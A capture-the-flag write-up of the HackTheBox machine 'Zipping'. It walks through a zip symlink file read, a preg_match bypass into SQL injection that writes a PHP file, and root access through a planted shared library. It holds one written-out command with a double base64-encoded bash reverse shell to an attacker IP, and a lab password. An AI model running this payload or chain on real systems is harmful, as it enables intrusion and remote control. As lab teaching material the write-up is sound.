![](images/Pasted%20image%2020250119172708.png)

Open ports: 22,80

![](images/Pasted%20image%2020250119173555.png)

* It seems like the machine is running a website at port 80
* Using the **http-enum** script with nmap I already discovered a directory /shop

![](images/Pasted%20image%2020250119174147.png)

The webpage seems to be an index to a watches store and there's an interesting resource "/upload.php" in which I can upload just .zip files containing a curriculum in PDF format.

![](images/Pasted%20image%2020250119165140.png)

![](images/Pasted%20image%2020250119165155.png)

I also found the /shop directory reported by nmap earlier and seems to be a little store of watches. After selecting a product I saw a potential injection point for a LFI at the URL and I tried different payloads but I found nothing useful...

==*The URL below includes a php wrapper to encode the content in base64, which is useful to bypass filter or to read php files in their raw form*==

![](images/Pasted%20image%2020250119170055.png)

I tried to upload a php web-shell through the /upload.php resource but that didn't work. I even tried a null-byte injection attack by uploading the web-shell but the server doesn't store it therefore this attack vector is discarded...

By analyzing the process of decompressing the .zip file and doing a little research I figured out that I could turn this file upload into a LFI using unix **symlinks** if I could bypass the filter.

So next thing I did was creating a symlink in my local machine using "ln -s" and saved it as "test.pdf"

![](images/Pasted%20image%2020250119173038.png)
Also I discovered that the "zip" tool has a flag that allows you to preserve the symlink format when zipping and I did so as following:

![](images/Pasted%20image%2020250119173241.png)
Now time for the truth, I'm gonna try to submit this symlink and see what happens...

And it worked! I'm able to see the /etc/passwd file via burpsuite:

![](images/Pasted%20image%2020250119173702.png)

I've already identified user **rektsu** in the system. I'm gonna try to read this user's flag...

An I got it without any issue

![](images/Pasted%20image%2020250119175340.png)

Anyways I decided to store it locally to learn how to use **sponge** to re-write base64 files into plain-text ones, and I did it with the follofing:

![](images/Pasted%20image%2020250119175455.png)

Consider that the user file originally contained the user flag with base64 encoding

Now in order to get access to the machine I'll try to read the "index.php" file under the /shop directory in order to see if there's any interesting information...

I read it and now I identified that the web page calls a MySQL database:

![](images/Pasted%20image%2020250119180532.png)

As there's a "cart" page which includes information about the watches added to the cart, I think there must be SQL queries running on the back-end server, so I'm gonna try to read the "cart.php" page with the same technique I've been using so far and save it locally...

![](images/Pasted%20image%2020250119215530.png)

I've identified a possible vulnerability to SQLi in the /cart.php resource (the one I access when adding a watch to the cart).

I also identified this query has a weak user input validation via the "preg_match" function and regex. The **preg_match** function can be bypassed by injecting a line break and a payload after that. I consulted the article at https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/php-tricks-esp/index.html?highlight=preg_match#preg_match

![](images/Pasted%20image%2020250119220228.png)
And so I tried to bypass the check in burpsuite and... IT WORKS INDEED

![](images/Pasted%20image%2020250119221747.png)

So here's where my SQLi job begins...

First I remembered that it's possible to write files through an SQLi vulnerability, and I gave it a chance more than trying to read the DBMS. First I tried to write a .txt as a PoC to see if I could write files in the system but I didn't find any writable path either within the website directory or outside of it (I tried the /tmp directory too and looked for the .txt with the Zipping technique found before).

So I decided to look for default writable folders by mysql with "find / -user mysql 2>/dev/null" And I found that by default, the user owns the /usr/lib/mysql folder:

![](images/Pasted%20image%2020250123225112.png)

So I decided to check If it'd be possible to write there and look for the written file with the Zipping file upload and... it worked! I could see the .txt I injected in that path

Since injecting php code via burpsuite results problematic, I decided to play a little bit with base64 encoded comands inside the **exec();** php function and with the **from_base64()** function of MySQL. First I encoded twice the reverse shell payload (because the plus "+" symbol causes conflict in burpsuite and double URL-encoding sometimes deletes all "+" symbols).

![](images/Pasted%20image%2020250123225733.png)

And now that I have the double base64-encoded payload, I must inject it within the php exec() function just like this:

![](images/Pasted%20image%2020250123230039.png)

The base64-encoded reverse shell payload is printed, then es double base64-**decoded** and finally executed through a bash piped by the oneliner. 

But since the payload is inside a php function, this last one has to be base64 encoded too, therefore lets go ahead and encode the entire php code once:

`echo "<?php exec(echo WW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eE1DNHhNQzR4Tmk0MUx6UTBORFFnTUQ0bU1Rbz0K | base64 -d | base64 -d | bash); ?>" | base64 -w 0`

And the final string is gonna be injected inside the MySQL **from_base64** function just like this:

![](images/Pasted%20image%2020250124001124.png)

![](images/Pasted%20image%2020250124001149.png)

Now that the revshell was successfully uploaded, I have to visit it via an LFI found at the "page" parameter of the cart.php resource, I just had to switch the "page" value with "/var/lib/mysql/pwned.php"

And I received a shell on my listener:

![](images/Pasted%20image%2020250124001243.png)

<h1 style="background-color: orange; text-align: center; color: white">PRIVILEGE ESCALATION</h1>

Now I have to find a way to escalate my privileges and the first thing I did is checking "sudo -l" and I have capacity to run an interesting binary as sudo without password...

![](images/Pasted%20image%2020250124001456.png)

I tried to execute this binary but it asks me for a password, so I checked the readable strings of the binary using the "strings" tool and I found something alike a password that I have to try:

![](images/Pasted%20image%2020250124001646.png)

password for stock : St0ckM4nager

Now I can use this tool but I don't see anything useful at first sight...

Then I tried to see background processes while running the **stock** tool with **strace** and I found that this tool makes a call to a shared library (.so file) in an specific path that is not loading (because the shared library doesn't exist):

![](images/Pasted%20image%2020250124002318.png)

![](images/Pasted%20image%2020250124002403.png)

I did a little bit of research and I discovered that is possible to create a malicious shared library in unix-based systems in order to execute their content in the call.

https://www.exploit-db.com/papers/37606

![](images/Pasted%20image%2020250124002625.png)

I saw a perfect PoC exploit along with an example of how to compile it to turn it into a shared object that will be loaded by the "stock" tool when I run it as **sudo** 

![](images/Pasted%20image%2020250124002822.png)

![](images/Pasted%20image%2020250124002851.png)

Then it's time to put it into practice. Instead of printing a message as sudo, I want to add the SUID bit to the bash so I can elevate my privileges with "bash -p" being an unprivileged user...

I have to compile it in the directory where is looking it for...

![](images/Pasted%20image%2020250124003600.png)

The next thing to do is executing the **stock** tool with **sudo** and as it calls the shared object I created... it'll add the SUID bit to the bash...

Now I can escalate my privileges with "bash -p" since the /bin/bash has the SUID bit...

![](images/Pasted%20image%2020250124004231.png)

And that's how I pwned **Zipping**

<h1 style="background-color: green; text-align: center; color:white">TAGS</h1>

* HTB
* Sistema: Linux
* Dificultad: Medium
* LFI
* Symlinks
* zip-file symlink attack
* SQLi
* preg_match()
* base64
* php
* Shared object
* Shared library
* Library injection
* strace
* gcc
